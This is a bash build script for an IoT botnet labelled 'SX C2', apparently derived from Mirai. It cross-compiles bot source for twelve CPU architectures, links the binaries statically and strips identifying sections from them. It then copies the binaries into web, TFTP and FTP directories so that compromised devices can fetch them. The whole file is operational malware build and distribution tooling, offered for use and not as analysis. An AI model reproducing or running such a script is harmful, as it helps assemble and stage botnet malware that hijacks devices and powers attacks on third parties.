#!/bin/bash
# SX C2 — Bot Build Script
# Requires cross-compilers in /etc/xcompile/ or standard gcc cross packages

set -e

# ─── Cross-compiler paths (xcompile toolkit) ───────────────────────────────
export PATH=$PATH:/etc/xcompile/armv4l/bin
export PATH=$PATH:/etc/xcompile/armv5l/bin
export PATH=$PATH:/etc/xcompile/armv6l/bin
export PATH=$PATH:/etc/xcompile/armv7l/bin
export PATH=$PATH:/etc/xcompile/i586/bin
export PATH=$PATH:/etc/xcompile/m68k/bin
export PATH=$PATH:/etc/xcompile/mips/bin
export PATH=$PATH:/etc/xcompile/mipsel/bin
export PATH=$PATH:/etc/xcompile/powerpc/bin
export PATH=$PATH:/etc/xcompile/sh4/bin
export PATH=$PATH:/etc/xcompile/sparc/bin
export PATH=$PATH:/etc/xcompile/x86_64/bin

# ─── Directories ────────────────────────────────────────────────────────────
mkdir -p ./release
mkdir -p /var/www/html/sx      2>/dev/null || mkdir -p ./www/html/sx
mkdir -p /var/lib/tftpboot     2>/dev/null || mkdir -p ./tftpboot
mkdir -p /var/ftp              2>/dev/null || mkdir -p ./ftp

# ─── Compile functions ───────────────────────────────────────────────────────
compile_bot() {
    local CROSS="$1"
    local OUT="$2"
    local EXTRA="$3"
    echo "[*] Building $OUT ..."
    "$CROSS-gcc" -std=c99 $EXTRA bot/*.c \
        -O3 -fomit-frame-pointer \
        -fdata-sections -ffunction-sections \
        -Wl,--gc-sections -lpthread \
        -o "release/$OUT" \
        -DMIRAI_BOT_ARCH=\"$CROSS\" 2>&1
    "$CROSS-strip" "release/$OUT" -S --strip-unneeded \
        --remove-section=.note.gnu.gold-version \
        --remove-section=.comment \
        --remove-section=.note \
        --remove-section=.note.ABI-tag \
        --remove-section=.jcr \
        --remove-section=.got.plt \
        --remove-section=.eh_frame \
        --remove-section=.eh_frame_ptr \
        --remove-section=.eh_frame_hdr 2>/dev/null || true
    echo "[+] $OUT done"
}

compile_bot_arm7() {
    local CROSS="$1"
    local OUT="$2"
    local EXTRA="$3"
    echo "[*] Building $OUT (arm7) ..."
    "$CROSS-gcc" -std=c99 $EXTRA bot/*.c \
        -O3 -fomit-frame-pointer \
        -fdata-sections -ffunction-sections \
        -Wl,--gc-sections -lpthread \
        -o "release/$OUT" \
        -DMIRAI_BOT_ARCH=\"$CROSS\" 2>&1
    echo "[+] $OUT done"
}

# ─── Clean old builds ────────────────────────────────────────────────────────
echo "[*] Cleaning old builds..."
rm -f ./release/*

# ─── Build all architectures ─────────────────────────────────────────────────
compile_bot     i586    sx.x86      "-static"
compile_bot     x86_64  sx.x86_64   "-static"
compile_bot     mips    sx.mips     "-static"
compile_bot     mipsel  sx.mipsel   "-static"
compile_bot     armv4l  sx.arm4     "-static"
compile_bot     armv5l  sx.arm5     "-static"
compile_bot     armv6l  sx.arm6     "-static"
compile_bot_arm7 armv7l sx.arm7    "-static"
compile_bot     powerpc sx.ppc      "-static"
compile_bot     m68k    sx.m68k     "-static"
compile_bot     sh4     sx.sh4      "-static"
compile_bot     sparc   sx.spc      "-static"

# ─── Copy to web server ───────────────────────────────────────────────────────
if [ -d "/var/www/html/sx" ]; then
    cp release/sx.* /var/www/html/sx/
    echo "[+] Binaries copied to /var/www/html/sx/"
elif [ -d "./www/html/sx" ]; then
    cp release/sx.* ./www/html/sx/
    echo "[+] Binaries copied to ./www/html/sx/"
fi

# ─── Copy to tftp ────────────────────────────────────────────────────────────
if [ -d "/var/lib/tftpboot" ]; then
    cp release/sx.* /var/lib/tftpboot/
elif [ -d "./tftpboot" ]; then
    cp release/sx.* ./tftpboot/
fi

echo ""
echo "┌──────────────────────────────────┐"
echo "│        Build Complete            │"
echo "└──────────────────────────────────┘"
ls -lh ./release/
